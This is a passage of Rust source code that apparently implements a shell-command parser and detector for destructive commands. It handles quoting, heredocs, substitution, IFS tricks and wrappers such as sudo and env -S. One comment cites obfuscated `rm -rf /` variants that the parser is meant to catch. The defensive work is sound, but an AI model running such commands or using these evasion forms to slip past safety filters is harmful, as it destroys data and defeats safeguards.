                        &mut current_word,
                        &mut in_word,
                        &mut word_quoted,
                        &mut next_word_target,
                    );
                    flush_segment(
                        &mut out.segments,
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut pending_heredocs,
                    );
                    next_word_target = NextWordTarget::Args;
                    out.has_control_operators = true;
                    if matches!(peek_char(&chars), Some('|' | '&')) {
                        let _ = chars.next();
                    }
                }
                '&' => {
                    if peek_char(&chars) == Some('>') {
                        // Bash `&>` / `&>>` 重定向：留在当前命令段内，不拆分段
                        let _ = chars.next();
                        if peek_char(&chars) == Some('>') {
                            let _ = chars.next();
                        }
                        flush_word(
                            &mut current_words,
                            &mut current_stdin_payloads,
                            &mut current_word,
                            &mut in_word,
                            &mut word_quoted,
                            &mut next_word_target,
                        );
                        out.has_redirection = true;
                        next_word_target = NextWordTarget::DiscardRedir;
                    } else {
                        flush_word(
                            &mut current_words,
                            &mut current_stdin_payloads,
                            &mut current_word,
                            &mut in_word,
                            &mut word_quoted,
                            &mut next_word_target,
                        );
                        flush_segment(
                            &mut out.segments,
                            &mut current_words,
                            &mut current_stdin_payloads,
                            &mut pending_heredocs,
                        );
                        next_word_target = NextWordTarget::Args;
                        out.has_control_operators = true;
                        if peek_char(&chars) == Some('&') {
                            let _ = chars.next();
                        }
                    }
                }
                '>' | '<' => {
                    if peek_char(&chars) == Some('(') {
                        let _ = chars.next();
                        flush_word(
                            &mut current_words,
                            &mut current_stdin_payloads,
                            &mut current_word,
                            &mut in_word,
                            &mut word_quoted,
                            &mut next_word_target,
                        );
                        flush_segment(
                            &mut out.segments,
                            &mut current_words,
                            &mut current_stdin_payloads,
                            &mut pending_heredocs,
                        );
                        next_word_target = NextWordTarget::Args;
                        out.has_redirection = true;
                        out.has_expansion_or_subshell = true;
                        let inner = consume_balanced_parens(&mut chars);
                        merge_nested_shell(&inner, &mut out, depth);
                    } else {
                        // 丢弃紧贴重定向符前的数字文件描述符（如 `2>/dev/null` 中的 `2`）
                        if in_word
                            && !word_quoted
                            && !current_word.is_empty()
                            && current_word.bytes().all(|b| b.is_ascii_digit())
                        {
                            current_word.clear();
                            in_word = false;
                        } else {
                            flush_word(
                                &mut current_words,
                                &mut current_stdin_payloads,
                                &mut current_word,
                                &mut in_word,
                                &mut word_quoted,
                                &mut next_word_target,
                            );
                        }
                        out.has_redirection = true;
                        if ch == '<' && peek_char(&chars) == Some('<') {
                            let _ = chars.next();
                            if peek_char(&chars) == Some('<') {
                                // Here-string (`<<<`)：记录其词作为当前段 stdin 载荷
                                let _ = chars.next();
                                next_word_target = NextWordTarget::HereString;
                            } else {
                                // Heredoc (`<<` / `<<-`)：立即解析界定符并在换行后消费正文
                                let strip_tabs = if peek_char(&chars) == Some('-') {
                                    let _ = chars.next();
                                    true
                                } else {
                                    false
                                };
                                if let Some((delimiter, quoted)) =
                                    parse_heredoc_delimiter(&mut chars)
                                {
                                    pending_heredocs.push_back(PendingHeredoc {
                                        delimiter,
                                        strip_tabs,
                                        quoted,
                                        target: HeredocTarget::CurrentSegment,
                                    });
                                }
                            }
                        } else {
                            if matches!(peek_char(&chars), Some('&' | '|' | '>'))
                                || peek_char(&chars) == Some(ch)
                            {
                                let _ = chars.next();
                            }
                            next_word_target = NextWordTarget::DiscardRedir;
                        }
                    }
                }
                '`' => {
                    flush_word(
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut current_word,
                        &mut in_word,
                        &mut word_quoted,
                        &mut next_word_target,
                    );
                    flush_segment(
                        &mut out.segments,
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut pending_heredocs,
                    );
                    next_word_target = NextWordTarget::Args;
                    out.has_expansion_or_subshell = true;
                    let inner = consume_backtick_inner(&mut chars, false);
                    merge_nested_shell(&inner, &mut out, depth);
                }
                '(' | ')' => {
                    flush_word(
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut current_word,
                        &mut in_word,
                        &mut word_quoted,
                        &mut next_word_target,
                    );
                    flush_segment(
                        &mut out.segments,
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut pending_heredocs,
                    );
                    next_word_target = NextWordTarget::Args;
                    out.has_expansion_or_subshell = true;
                }
                '{' | '}' => {
                    out.has_expansion_or_subshell = true;
                    let is_standalone_group_delim = !in_word
                        && peek_char(&chars).is_none_or(|next| {
                            next.is_whitespace() || matches!(next, ';' | '|' | '&' | ')')
                        });
                    if is_standalone_group_delim {
                        flush_segment(
                            &mut out.segments,
                            &mut current_words,
                            &mut current_stdin_payloads,
                            &mut pending_heredocs,
                        );
                        next_word_target = NextWordTarget::Args;
                    } else {
                        in_word = true;
                        current_word.push(ch);
                    }
                }
                '$' => {
                    out.has_expansion_or_subshell = true;
                    if peek_char(&chars) == Some('\'') {
                        // ANSI-C 引号 `$'...'`：解码转义序列并拼入当前词（捕获 `rm -rf $'/'` 与 `r$''m -rf /`）
                        let _ = chars.next();
                        out.has_quotes = true;
                        word_quoted = true;
                        in_word = true;
                        if !consume_ansi_c_quote(&mut chars, &mut current_word) {
                            out.has_unclosed_quote = true;
                        }
                    } else if peek_char(&chars) == Some('"') {
                        let _ = chars.next();
                        out.has_quotes = true;
                        word_quoted = true;
                        in_word = true;
                        quote = QuoteState::Double;
                    } else if peek_char(&chars) == Some('(') {
                        let _ = chars.next();
                        flush_word(
                            &mut current_words,
                            &mut current_stdin_payloads,
                            &mut current_word,
                            &mut in_word,
                            &mut word_quoted,
                            &mut next_word_target,
                        );
                        flush_segment(
                            &mut out.segments,
                            &mut current_words,
                            &mut current_stdin_payloads,
                            &mut pending_heredocs,
                        );
                        next_word_target = NextWordTarget::Args;
                        let inner = consume_balanced_parens(&mut chars);
                        merge_nested_shell(&inner, &mut out, depth);
                    } else if peek_char(&chars) == Some('{') {
                        let _ = chars.next();
                        let brace_body =
                            consume_and_scan_brace_expansion(&mut chars, false, &mut out, depth);
                        if is_ifs_var_expr(&brace_body) {
                            flush_word(
                                &mut current_words,
                                &mut current_stdin_payloads,
                                &mut current_word,
                                &mut in_word,
                                &mut word_quoted,
                                &mut next_word_target,
                            );
                        } else {
                            in_word = true;
                            current_word.push_str("${");
                            current_word.push_str(&brace_body);
                            current_word.push('}');
                        }
                    } else if is_unbraced_ifs_ahead(chars.as_str()) {
                        let _ = chars.next();
                        let _ = chars.next();
                        let _ = chars.next();
                        flush_word(
                            &mut current_words,
                            &mut current_stdin_payloads,
                            &mut current_word,
                            &mut in_word,
                            &mut word_quoted,
                            &mut next_word_target,
                        );
                    } else {
                        in_word = true;
                        current_word.push('$');
                    }
                }
                '*' | '?' | '[' | ']' => {
                    out.has_glob_or_tilde = true;
                    in_word = true;
                    current_word.push(ch);
                }
                '~' => {
                    if !in_word || current_word.ends_with('=') {
                        out.has_glob_or_tilde = true;
                    }
                    in_word = true;
                    current_word.push('~');
                }
                c if c.is_whitespace() => {
                    out.has_non_ascii_ws = true;
                    flush_word(
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut current_word,
                        &mut in_word,
                        &mut word_quoted,
                        &mut next_word_target,
                    );
                }
                c => {
                    in_word = true;
                    current_word.push(c);
                }
            },
        }
    }

    if quote != QuoteState::None {
        out.has_unclosed_quote = true;
    }
    flush_word(
        &mut current_words,
        &mut current_stdin_payloads,
        &mut current_word,
        &mut in_word,
        &mut word_quoted,
        &mut next_word_target,
    );
    flush_segment(
        &mut out.segments,
        &mut current_words,
        &mut current_stdin_payloads,
        &mut pending_heredocs,
    );
    out
}

#[allow(clippy::too_many_lines)]
fn consume_and_scan_brace_expansion(
    chars: &mut std::str::Chars<'_>,
    in_double_quotes: bool,
    out: &mut ParsedShellCommand,
    depth: u8,
) -> String {
    #[derive(Clone, Copy, PartialEq, Eq)]
    enum BraceQuote {
        None,
        Single,
        Double,
        AnsiC,
    }

    let mut body = String::new();
    let mut quote = BraceQuote::None;

    while let Some(c) = chars.next() {
        match quote {
            BraceQuote::Single => {
                body.push(c);
                if c == '\'' {
                    quote = BraceQuote::None;
                }
            }
            BraceQuote::AnsiC => {
                body.push(c);
                if c == '\\' {
                    if let Some(next) = chars.next() {
                        body.push(next);
                    }
                } else if c == '\'' {
                    quote = BraceQuote::None;
                }
            }
            BraceQuote::Double => match c {
                '\\' => {
                    body.push(c);
                    if let Some(next) = chars.next() {
                        body.push(next);
                    }
                }
                '"' => {
                    body.push(c);
                    quote = BraceQuote::None;
                }
                '$' if peek_char(chars) == Some('(') => {
                    let _ = chars.next();
                    let inner = consume_balanced_parens(chars);
                    body.push_str("$(");
                    body.push_str(&inner);
                    body.push(')');
                    merge_nested_shell(&inner, out, depth);
                }
                '$' if peek_char(chars) == Some('{') => {
                    let _ = chars.next();
                    let nested = if depth >= MAX_SHELL_EVAL_DEPTH {
                        out.depth_exceeded = true;
                        String::new()
                    } else {
                        consume_and_scan_brace_expansion(chars, true, out, depth + 1)
                    };
                    body.push_str("${");
                    body.push_str(&nested);
                    body.push('}');
                }
                '`' => {
                    let inner = consume_backtick_inner(chars, true);
                    body.push('`');
                    body.push_str(&inner);
                    body.push('`');
                    merge_nested_shell(&inner, out, depth);
                }
                _ => body.push(c),
            },
            BraceQuote::None => match c {
                '}' => break,
                '\\' => {
                    body.push(c);
                    if let Some(next) = chars.next() {
                        body.push(next);
                    }
                }
                '\'' if !in_double_quotes => {
                    body.push(c);
                    quote = BraceQuote::Single;
                }
                '"' => {
                    body.push(c);
                    quote = BraceQuote::Double;
                }
                '$' if !in_double_quotes && peek_char(chars) == Some('\'') => {
                    let _ = chars.next();
                    body.push_str("$'");
                    quote = BraceQuote::AnsiC;
                }
                '$' if peek_char(chars) == Some('(') => {
                    let _ = chars.next();
                    let inner = consume_balanced_parens(chars);
                    body.push_str("$(");
                    body.push_str(&inner);
                    body.push(')');
                    merge_nested_shell(&inner, out, depth);
                }
                '$' if peek_char(chars) == Some('{') => {
                    let _ = chars.next();
                    let nested = if depth >= MAX_SHELL_EVAL_DEPTH {
                        out.depth_exceeded = true;
                        String::new()
                    } else {
                        consume_and_scan_brace_expansion(chars, in_double_quotes, out, depth + 1)
                    };
                    body.push_str("${");
                    body.push_str(&nested);
                    body.push('}');
                }
                '`' => {
                    let inner = consume_backtick_inner(chars, in_double_quotes);
                    body.push('`');
                    body.push_str(&inner);
                    body.push('`');
                    merge_nested_shell(&inner, out, depth);
                }
                _ => body.push(c),
            },
        }
    }
    body
}

fn is_unbraced_ifs_ahead(rest: &str) -> bool {
    rest.strip_prefix("IFS").is_some_and(|after| {
        after
            .chars()
            .next()
            .is_none_or(|c| !(c.is_ascii_alphanumeric() || c == '_'))
    })
}

fn is_ifs_var_expr(expr: &str) -> bool {
    expr == "IFS"
        || expr.strip_prefix("IFS").is_some_and(|after| {
            after
                .chars()
                .next()
                .is_some_and(|c| matches!(c, ':' | '-' | '+' | '=' | '?' | '#' | '%' | '/'))
        })
}

fn parse_heredoc_delimiter(chars: &mut std::str::Chars<'_>) -> Option<(String, bool)> {
    while matches!(peek_char(chars), Some(' ' | '\t')) {
        let _ = chars.next();
    }
    let mut delim = String::new();
    let mut quoted = false;
    while let Some(c) = peek_char(chars) {
        if matches!(
            c,
            ' ' | '\t' | '\n' | '\r' | ';' | '|' | '&' | '<' | '>' | '(' | ')'
        ) {
            break;
        }
        let _ = chars.next();
        match c {
            '\'' => {
                quoted = true;
                for inner in chars.by_ref() {
                    if inner == '\'' {
                        break;
                    }
                    delim.push(inner);
                }
            }
            '"' => {
                quoted = true;
                while let Some(inner) = chars.next() {
                    if inner == '"' {
                        break;
                    }
                    if inner == '\\'
                        && let Some(escaped) = chars.next()
                    {
                        delim.push(escaped);
                    } else {
                        delim.push(inner);
                    }
                }
            }
            '\\' => {
                quoted = true;
                if let Some(escaped) = chars.next() {
                    delim.push(escaped);
                }
            }
            other => delim.push(other),
        }
    }
    (!delim.is_empty()).then_some((delim, quoted))
}

fn consume_pending_heredocs(
    chars: &mut std::str::Chars<'_>,
    pending: &mut VecDeque<PendingHeredoc>,
    out: &mut ParsedShellCommand,
    depth: u8,
) {
    while let Some(hd) = pending.pop_front() {
        let mut body = String::new();
        loop {
            let mut line = String::new();
            let mut any_char = false;
            for c in chars.by_ref() {
                any_char = true;
                if c == '\n' {
                    break;
                }
                line.push(c);
            }
            if !any_char {
                break;
            }
            if line.ends_with('\r') {
                line.pop();
            }
            let effective_line = if hd.strip_tabs {
                line.trim_start_matches('\t')
            } else {
                line.as_str()
            };
            if effective_line == hd.delimiter {
                break;
            }
            if !body.is_empty() {
                body.push('\n');
            }
            body.push_str(effective_line);
        }

        if !body.is_empty() {
            if let HeredocTarget::Segment(seg_idx) = hd.target
                && let Some(seg) = out.segments.get_mut(seg_idx)
            {
                seg.stdin_payloads.push(body.clone());
            }
            // 非引号界定的 heredoc 正文会跨多行求值 `$(...)` 与反引号命令替换
            if !hd.quoted {
                scan_unquoted_heredoc_substitutions(&body, out, depth);
            }
        }
    }
}

fn scan_unquoted_heredoc_substitutions(body: &str, out: &mut ParsedShellCommand, depth: u8) {
    let mut chars = body.chars();
    while let Some(c) = chars.next() {
        match c {
            '\\' => {
                let _ = chars.next();
            }
            '$' if peek_char(&chars) == Some('(') => {
                let _ = chars.next();
                out.has_expansion_or_subshell = true;
                let inner = consume_balanced_parens(&mut chars);
                merge_nested_shell(&inner, out, depth);
            }
            '`' => {
                out.has_expansion_or_subshell = true;
                let inner = consume_backtick_inner(&mut chars, false);
                merge_nested_shell(&inner, out, depth);
            }
            _ => {}
        }
    }
}

fn consume_ansi_c_quote(chars: &mut std::str::Chars<'_>, out_word: &mut String) -> bool {
    while let Some(c) = chars.next() {
        if c == '\'' {
            return true;
        }
        if c != '\\' {
            out_word.push(c);
            continue;
        }
        let Some(esc) = chars.next() else {
            return false;
        };
        match esc {
            '\\' => out_word.push('\\'),
            '\'' => out_word.push('\''),
            '"' => out_word.push('"'),
            'a' => out_word.push('\x07'),
            'b' => out_word.push('\x08'),
            'e' | 'E' => out_word.push('\x1b'),
            'f' => out_word.push('\x0c'),
            'n' => out_word.push('\n'),
            'r' => out_word.push('\r'),
            't' => out_word.push('\t'),
            'v' => out_word.push('\x0b'),
            '?' => out_word.push('?'),
            'x' => {
                if let Some(val) = consume_hex_digits(chars, 2)
                    && let Ok(byte) = u8::try_from(val)
                {
                    out_word.push(char::from(byte));
                }
            }
            'u' => {
                if let Some(val) = consume_hex_digits(chars, 4)
                    && let Some(decoded) = char::from_u32(val)
                {
                    out_word.push(decoded);
                }
            }
            'U' => {
                if let Some(val) = consume_hex_digits(chars, 8)
                    && let Some(decoded) = char::from_u32(val)
                {
                    out_word.push(decoded);
                }
            }
            'c' => {
                if let Some(ctrl) = chars.next()
                    && ctrl.is_ascii()
                {
                    let byte = (ctrl.to_ascii_uppercase() as u8) ^ 0x40;
                    out_word.push(char::from(byte));
                }
            }
            d @ '0'..='7' => {
                let mut val = u32::from(d as u8 - b'0');
                for _ in 0..2 {
                    if let Some(next_d @ '0'..='7') = peek_char(chars) {
                        let _ = chars.next();
                        val = (val << 3) | u32::from(next_d as u8 - b'0');
                    } else {
                        break;
                    }
                }
                if let Ok(byte) = u8::try_from(val & 0xFF) {
                    out_word.push(char::from(byte));
                }
            }
            other => {
                out_word.push('\\');
                out_word.push(other);
            }
        }
    }
    false
}

fn consume_hex_digits(chars: &mut std::str::Chars<'_>, max_digits: usize) -> Option<u32> {
    let mut val = 0u32;
    let mut count = 0usize;
    while count < max_digits {
        let Some(digit) = peek_char(chars).and_then(|c| c.to_digit(16)) else {
            break;
        };
        let _ = chars.next();
        val = (val << 4) | digit;
        count += 1;
    }
    (count > 0).then_some(val)
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum CaseFrameState {
    AfterCase,
    ExpectIn,
    InPattern,
    InBody,
}

struct CaseFrame {
    paren_depth: usize,
    state: CaseFrameState,
}

fn finish_case_word(
    in_word: &mut bool,
    word: &mut String,
    quoted: &mut bool,
    expect_cmd: &mut bool,
    case_stack: &mut Vec<CaseFrame>,
    depth: usize,
) {
    if !*in_word {
        *quoted = false;
        word.clear();
        return;
    }
    *in_word = false;
    let w = std::mem::take(word);
    let was_quoted = std::mem::replace(quoted, false);

    if let Some(top) = case_stack.last_mut()
        && top.paren_depth == depth
    {
        match top.state {
            CaseFrameState::AfterCase => {
                top.state = CaseFrameState::ExpectIn;
                *expect_cmd = false;
                return;
            }
            CaseFrameState::ExpectIn => {
                if !was_quoted && w == "in" {
                    top.state = CaseFrameState::InPattern;
                } else {
                    case_stack.pop();
                }
                *expect_cmd = false;
                return;
            }
            CaseFrameState::InPattern => {
                if !was_quoted && w == "esac" {
                    case_stack.pop();
                    *expect_cmd = false;
                }
                return;
            }
            CaseFrameState::InBody => {
                if !was_quoted && *expect_cmd && w == "esac" {
                    case_stack.pop();
                    *expect_cmd = false;
                    return;
                }
            }
        }
    }

    if !was_quoted && *expect_cmd {
        if w == "case" {
            case_stack.push(CaseFrame {
                paren_depth: depth,
                state: CaseFrameState::AfterCase,
            });
            *expect_cmd = false;
            return;
        }
        if matches!(
            w.as_str(),
            "if" | "then" | "elif" | "else" | "do" | "while" | "until" | "!" | "{"
        ) {
            *expect_cmd = true;
            return;
        }
    }
    *expect_cmd = false;
}

#[allow(clippy::too_many_lines)]
fn consume_balanced_parens(chars: &mut std::str::Chars<'_>) -> String {
    #[derive(Clone, Copy, PartialEq, Eq)]
    enum ParenQuote {
        None,
        Single,
        Double,
        AnsiC,
    }

    let mut inner = String::new();
    let mut depth = 1usize;
    let mut quote = ParenQuote::None;
    let mut at_word_start = true;
    let mut expect_cmd = true;
    let mut in_word = false;
    let mut word_quoted = false;
    let mut current_word = String::new();
    let mut case_stack: Vec<CaseFrame> = Vec::new();

    while let Some(c) = chars.next() {
        match quote {
            ParenQuote::Single => {
                inner.push(c);
                if c == '\'' {
                    quote = ParenQuote::None;
                }
            }
            ParenQuote::AnsiC => {
                inner.push(c);
                if c == '\\' {
                    if let Some(next) = chars.next() {
                        inner.push(next);
                    }
                } else if c == '\'' {
                    quote = ParenQuote::None;
                }
            }
            ParenQuote::Double => match c {
                '\\' => {
                    inner.push(c);
                    if let Some(next) = chars.next() {
                        inner.push(next);
                    }
                }
                '"' => {
                    inner.push(c);
                    quote = ParenQuote::None;
                }
                '$' if peek_char(chars) == Some('(') => {
                    let _ = chars.next();
                    let nested = consume_balanced_parens(chars);
                    inner.push_str("$(");
                    inner.push_str(&nested);
                    inner.push(')');
                }
                '`' => {
                    let nested = consume_backtick_inner(chars, true);
                    inner.push('`');
                    inner.push_str(&nested);
                    inner.push('`');
                }
                _ => inner.push(c),
            },
            ParenQuote::None => match c {
                '\\' => {
                    inner.push(c);
                    if let Some(next) = chars.next() {
                        inner.push(next);
                        current_word.push(next);
                    }
                    in_word = true;
                    word_quoted = true;
                    at_word_start = false;
                }
                '\'' => {
                    inner.push(c);
                    quote = ParenQuote::Single;
                    in_word = true;
                    word_quoted = true;
                    at_word_start = false;
                }
                '"' => {
                    inner.push(c);
                    quote = ParenQuote::Double;
                    in_word = true;
                    word_quoted = true;
                    at_word_start = false;
                }
                '$' if peek_char(chars) == Some('\'') => {
                    let _ = chars.next();
                    inner.push_str("$'");
                    quote = ParenQuote::AnsiC;
                    in_word = true;
                    word_quoted = true;
                    at_word_start = false;
                }
                '#' if at_word_start => {
                    finish_case_word(
                        &mut in_word,
                        &mut current_word,
                        &mut word_quoted,
                        &mut expect_cmd,
                        &mut case_stack,
                        depth,
                    );
                    inner.push(c);
                    for comment_ch in chars.by_ref() {
                        inner.push(comment_ch);
                        if comment_ch == '\n' {
                            expect_cmd = true;
                            break;
                        }
                    }
                    at_word_start = true;
                }
                '(' => {
                    finish_case_word(
                        &mut in_word,
                        &mut current_word,
                        &mut word_quoted,
                        &mut expect_cmd,
                        &mut case_stack,
                        depth,
                    );
                    inner.push(c);
                    let in_case_pattern = case_stack.last().is_some_and(|top| {
                        top.paren_depth == depth && top.state == CaseFrameState::InPattern
                    });
                    if !in_case_pattern {
                        depth += 1;
                        expect_cmd = true;
                    }
                    at_word_start = true;
                }
                ')' => {
                    finish_case_word(
                        &mut in_word,
                        &mut current_word,
                        &mut word_quoted,
                        &mut expect_cmd,
                        &mut case_stack,
                        depth,
                    );
                    if let Some(top) = case_stack.last_mut()
                        && top.paren_depth == depth
                        && top.state == CaseFrameState::InPattern
                    {
                        // `case` 模式分支结束符 `)`，不递减外层 `$(...)` 括号深度
                        inner.push(c);
                        top.state = CaseFrameState::InBody;
                        expect_cmd = true;
                        at_word_start = true;
                        continue;
                    }
                    depth -= 1;
                    if depth == 0 {
                        break;
                    }
                    inner.push(c);
                    at_word_start = false;
                    expect_cmd = false;
                }
                ';' => {
                    finish_case_word(
                        &mut in_word,
                        &mut current_word,
                        &mut word_quoted,
                        &mut expect_cmd,
                        &mut case_stack,
                        depth,
                    );
                    inner.push(c);
                    let mut is_case_term = false;
                    if peek_char(chars) == Some(';') {
                        let _ = chars.next();
                        inner.push(';');
                        is_case_term = true;
                        if peek_char(chars) == Some('&') {
                            let _ = chars.next();
                            inner.push('&');
                        }
                    } else if peek_char(chars) == Some('&') {
                        let _ = chars.next();
                        inner.push('&');
                        is_case_term = true;
                    }
                    if is_case_term
                        && let Some(top) = case_stack.last_mut()
                        && top.paren_depth == depth
                        && top.state == CaseFrameState::InBody
                    {
                        top.state = CaseFrameState::InPattern;
                    }
                    at_word_start = true;
                    expect_cmd = true;
                }
                '|' | '&' | '\n' => {
                    finish_case_word(
                        &mut in_word,
                        &mut current_word,
                        &mut word_quoted,
                        &mut expect_cmd,
                        &mut case_stack,
                        depth,
                    );
                    inner.push(c);
                    at_word_start = true;
                    expect_cmd = true;
                }
                w if w.is_whitespace() => {
                    finish_case_word(
                        &mut in_word,
                        &mut current_word,
                        &mut word_quoted,
                        &mut expect_cmd,
                        &mut case_stack,
                        depth,
                    );
                    inner.push(w);
                    at_word_start = true;
                }
                _ => {
                    inner.push(c);
                    in_word = true;
                    current_word.push(c);
                    at_word_start = false;
                }
            },
        }
    }
    inner
}

fn consume_backtick_inner(chars: &mut std::str::Chars<'_>, in_double_quotes: bool) -> String {
    let mut inner = String::new();
    while let Some(c) = chars.next() {
        if c == '`' {
            break;
        }
        if c == '\\'
            && let Some(next) = chars.next()
        {
            if matches!(next, '$' | '`' | '\\') || (in_double_quotes && next == '"') {
                inner.push(next);
            } else {
                inner.push('\\');
                inner.push(next);
            }
            continue;
        }
        inner.push(c);
    }
    inner
}

fn detect_destructive_shell_command(parsed: &ParsedShellCommand) -> Option<String> {
    detect_destructive_shell_command_depth(parsed, 0)
}

fn detect_destructive_shell_command_depth(
    parsed: &ParsedShellCommand,
    depth: u8,
) -> Option<String> {
    if parsed.depth_exceeded || depth > MAX_SHELL_EVAL_DEPTH {
        return Some(SHELL_DEPTH_EXCEEDED_REASON.to_owned());
    }
    let mut saw_root_or_home_producer = false;
    for segment in &parsed.segments {
        if let Some(reason) = detect_destructive_segment(
            &segment.words,
            &segment.stdin_payloads,
            depth,
            saw_root_or_home_producer,
        ) {
            return Some(reason);
        }
        if is_root_or_home_producer(&segment.words) {
            saw_root_or_home_producer = true;
        }
    }
    None
}

fn eval_nested_shell_script(script: &str, depth: u8) -> Option<String> {
    if depth >= MAX_SHELL_EVAL_DEPTH {
        return Some(SHELL_DEPTH_EXCEEDED_REASON.to_owned());
    }
    let sub = tokenize_shell_command_depth(script, depth + 1);
    detect_destructive_shell_command_depth(&sub, depth + 1)
}

/// 逐字符解析短选项簇（如 `-nu`、`-vk`、`-ca`）：若某短标志需要参数，消费当前词剩余部分或下一个词。
fn advance_short_flag_cluster(
    words: &[String],
    idx: usize,
    takes_arg: impl Fn(char) -> bool,
) -> usize {
    let arg = words[idx].as_str();
    for (byte_pos, ch) in arg[1..].char_indices() {
        if takes_arg(ch) {
            let rest = &arg[1 + byte_pos + ch.len_utf8()..];
            return if rest.is_empty() {
                (idx + 2).min(words.len())
            } else {
                idx + 1
            };
        }
    }
    idx + 1
}

fn is_root_or_home_producer(words: &[String]) -> bool {
    let idx = skip_command_wrappers(words, 0, &mut None);
    let Some(cmd) = words.get(idx) else {
        return false;
    };
    let base = cmd.rsplit('/').next().unwrap_or(cmd.as_str());
    match base {
        "find" => extract_find_roots(&words[idx + 1..])
            .iter()
            .any(|root| is_root_or_home_rm_target(root)),
        "echo" | "printf" | "ls" => words[idx + 1..]
            .iter()
            .any(|arg| is_root_or_home_rm_target(arg)),
        _ => false,
    }
}

#[allow(clippy::too_many_lines)]
fn skip_command_wrappers(words: &[String], depth: u8, nested_reason: &mut Option<String>) -> usize {
    let mut idx = 0usize;
    // 剥离前置 `KEY=VALUE` 环境变量赋值、Shell 控制关键字与常见执行包装器
    while idx < words.len() {
        let w = words[idx].as_str();
        if is_env_assignment(w) {
            idx += 1;
            continue;
        }
        let base = w.rsplit('/').next().unwrap_or(w);
        if matches!(
            base,
            "if" | "then"
                | "elif"
                | "else"
                | "do"
                | "while"
                | "until"
                | "!"
                | "builtin"
                | "nohup"
                | "setsid"
        ) {
            idx += 1;
            continue;
        }
        if base == "time" {
            idx += 1;
            while idx < words.len() && words[idx] == "-p" {
                idx += 1;
            }
            continue;
        }
        if base == "command" {
            idx += 1;
            while idx < words.len() && words[idx].starts_with('-') {
                let is_end = words[idx] == "--";
                idx += 1;
                if is_end {
                    break;
                }
            }
            continue;
        }
        if base == "exec" {
            idx += 1;
            while idx < words.len() && words[idx].starts_with('-') {
                let arg = words[idx].as_str();
                if arg == "--" {
                    idx += 1;
                    break;
                }
                if arg.starts_with("--") || arg.len() == 1 {
                    idx += 1;
                    continue;
                }
                idx = advance_short_flag_cluster(words, idx, |c| c == 'a');
            }
            continue;
        }
        if base == "env" {
            idx += 1;
            while idx < words.len() {
                let arg = words[idx].as_str();
                if arg == "--" {
                    idx += 1;
                    break;
                }
                if let Some(script) = arg.strip_prefix("--split-string=") {
                    if nested_reason.is_none()
                        && let Some(reason) = eval_nested_shell_script(script, depth)
                    {
                        *nested_reason = Some(reason);
                    }
                    idx += 1;
                    continue;
                }
                if arg == "--split-string" {
                    if let Some(script) = words.get(idx + 1)
                        && nested_reason.is_none()
                        && let Some(reason) = eval_nested_shell_script(script, depth)
                    {
                        *nested_reason = Some(reason);
                    }
                    idx = (idx + 2).min(words.len());
                    continue;
                }
                if matches!(arg, "--unset" | "--chdir" | "--argv0") {
                    idx = (idx + 2).min(words.len());
                    continue;
                }
                if arg.starts_with("--") || arg == "-" || is_env_assignment(arg) {
                    idx += 1;
                    continue;
                }
                if arg.starts_with('-') && arg.len() > 1 {
                    let mut consumed = false;
                    for (byte_pos, ch) in arg[1..].char_indices() {
                        let rest = &arg[1 + byte_pos + ch.len_utf8()..];
                        if ch == 'S' {
                            let script = if rest.is_empty() {
                                let s = words.get(idx + 1).map(String::as_str);
                                idx = (idx + 2).min(words.len());
                                s
                            } else {
                                idx += 1;
                                Some(rest)
                            };
                            if let Some(script) = script
                                && nested_reason.is_none()
                                && let Some(reason) = eval_nested_shell_script(script, depth)
                            {
                                *nested_reason = Some(reason);
                            }
                            consumed = true;
                            break;
                        }
                        if matches!(ch, 'u' | 'C' | 'P' | 'a') {
                            idx = if rest.is_empty() {
                                (idx + 2).min(words.len())
                            } else {
                                idx + 1
                            };
                            consumed = true;
                            break;
                        }
                    }
                    if !consumed {
                        idx += 1;
                    }
                    continue;
                }
                break;
            }
            continue;
        }
        if matches!(base, "sudo" | "doas") {
            idx += 1;
            while idx < words.len() {
                let arg = words[idx].as_str();
                if arg == "--" {
                    idx += 1;
                    break;
                }
                if matches!(
                    arg,
                    "--user"
                        | "--group"
                        | "--close-from"
                        | "--chdir"
                        | "--host"
                        | "--prompt"
                        | "--chroot"
                        | "--command-timeout"
                        | "--role"
                        | "--type"
                        | "--other-user"
                ) {
                    idx = (idx + 2).min(words.len());
                    continue;
                }
                if arg.starts_with("--") || arg == "-" || is_env_assignment(arg) {
                    idx += 1;
                    continue;
                }
                if arg.starts_with('-') && arg.len() > 1 {
                    idx = advance_short_flag_cluster(words, idx, |c| {
                        matches!(
                            c,
                            'u' | 'g'
                                | 'C'
                                | 'D'
                                | 'h'
                                | 'p'
                                | 'R'
                                | 'T'
                                | 'r'
                                | 't'
                                | 'a'
                                | 'c'
                                | 'U'
                        )
                    });
                    continue;
                }
                break;
            }
            continue;
        }
        if matches!(base, "nice" | "ionice" | "stdbuf") {
            idx += 1;
            while idx < words.len() && words[idx].starts_with('-') {
                let arg = words[idx].as_str();
                if arg == "--" {
                    idx += 1;
                    break;
                }
                let long_takes_val = match base {
                    "nice" => arg == "--adjustment",
                    "ionice" => matches!(arg, "--class" | "--classdata"),
                    "stdbuf" => matches!(arg, "--input" | "--output" | "--error"),
                    _ => false,
                };
                if long_takes_val {
                    idx = (idx + 2).min(words.len());
                    continue;
                }
                if arg.starts_with("--") || arg.len() == 1 {
                    idx += 1;
                    continue;
                }
                idx = advance_short_flag_cluster(words, idx, |c| match base {
                    "nice" => c == 'n',
                    "ionice" => matches!(c, 'c' | 'n' | 'p' | 'P' | 'u'),
                    "stdbuf" => matches!(c, 'i' | 'o' | 'e'),
                    _ => false,
                });
            }
            continue;
        }
        if base == "timeout" {
            idx += 1;
            while idx < words.len() && words[idx].starts_with('-') {
                let arg = words[idx].as_str();
                if arg == "--" {
                    idx += 1;
                    break;
                }
                if matches!(arg, "--kill-after" | "--signal") {
                    idx = (idx + 2).min(words.len());
                    continue;
                }
                if arg.starts_with("--") || arg.len() == 1 {
                    idx += 1;
                    continue;
                }
                idx = advance_short_flag_cluster(words, idx, |c| matches!(c, 'k' | 's'));
            }
            // 跳过 timeout 的时长位置参数
            if idx < words.len() {
                idx += 1;
            }
            continue;
        }
        break;
    }
    idx
}

